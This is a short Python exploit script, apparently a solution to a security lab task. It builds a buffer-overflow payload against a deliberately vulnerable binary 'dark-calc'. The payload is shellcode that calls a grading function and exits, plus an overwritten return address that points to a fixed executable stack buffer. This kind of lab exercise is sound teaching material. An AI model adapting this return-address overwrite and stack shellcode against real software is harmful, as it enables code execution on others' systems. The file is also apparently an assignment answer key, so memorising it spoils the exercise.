#!/usr/bin/env python3
"""Task 2: 在 attack/dark-calc 的栈上执行 shellcode，调用 grade_eval(4)。

dark-calc 用 init_fixed_stack() 通过 mmap(MAP_FIXED_NOREPLACE) 在
0x721000000000 处映射了一段 RWX 内存并把 rsp 固定到 0x721000801000，
所以 input() 的缓冲区地址是固定的：0x721000800fd0，不受 ASLR 影响。

shellcode（23 字节，放在 16 字节缓冲区 + 8 字节 saved rbp 里）：

    mov  edi, 4                 ; grade_eval 的参数
    mov  rax, 0x401a87          ; grade_eval 地址
    call rax                    ; 打印 "Hope A will be your grade!"
    push 0x401880               ; exit@plt
    ret                         ; 干净地退出

最后 8 字节把 input() 的返回地址改成缓冲区起始地址。
"""
import struct
import sys


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


GRADE_EVAL = 0x401A87
EXIT_PLT = 0x401880
BUFFER = 0x721000800FD0

shellcode = b"".join([
    b"\xbf\x04\x00\x00\x00",              # mov edi, 4
    b"\x48\xb8" + p64(GRADE_EVAL),        # mov rax, grade_eval
    b"\xff\xd0",                          # call rax
    b"\x68" + struct.pack("<I", EXIT_PLT),  # push exit@plt
    b"\xc3",                              # ret
])

assert len(shellcode) <= 24, len(shellcode)

payload = shellcode + b"\x90" * (24 - len(shellcode)) + p64(BUFFER)

sys.stdout.buffer.write(payload)
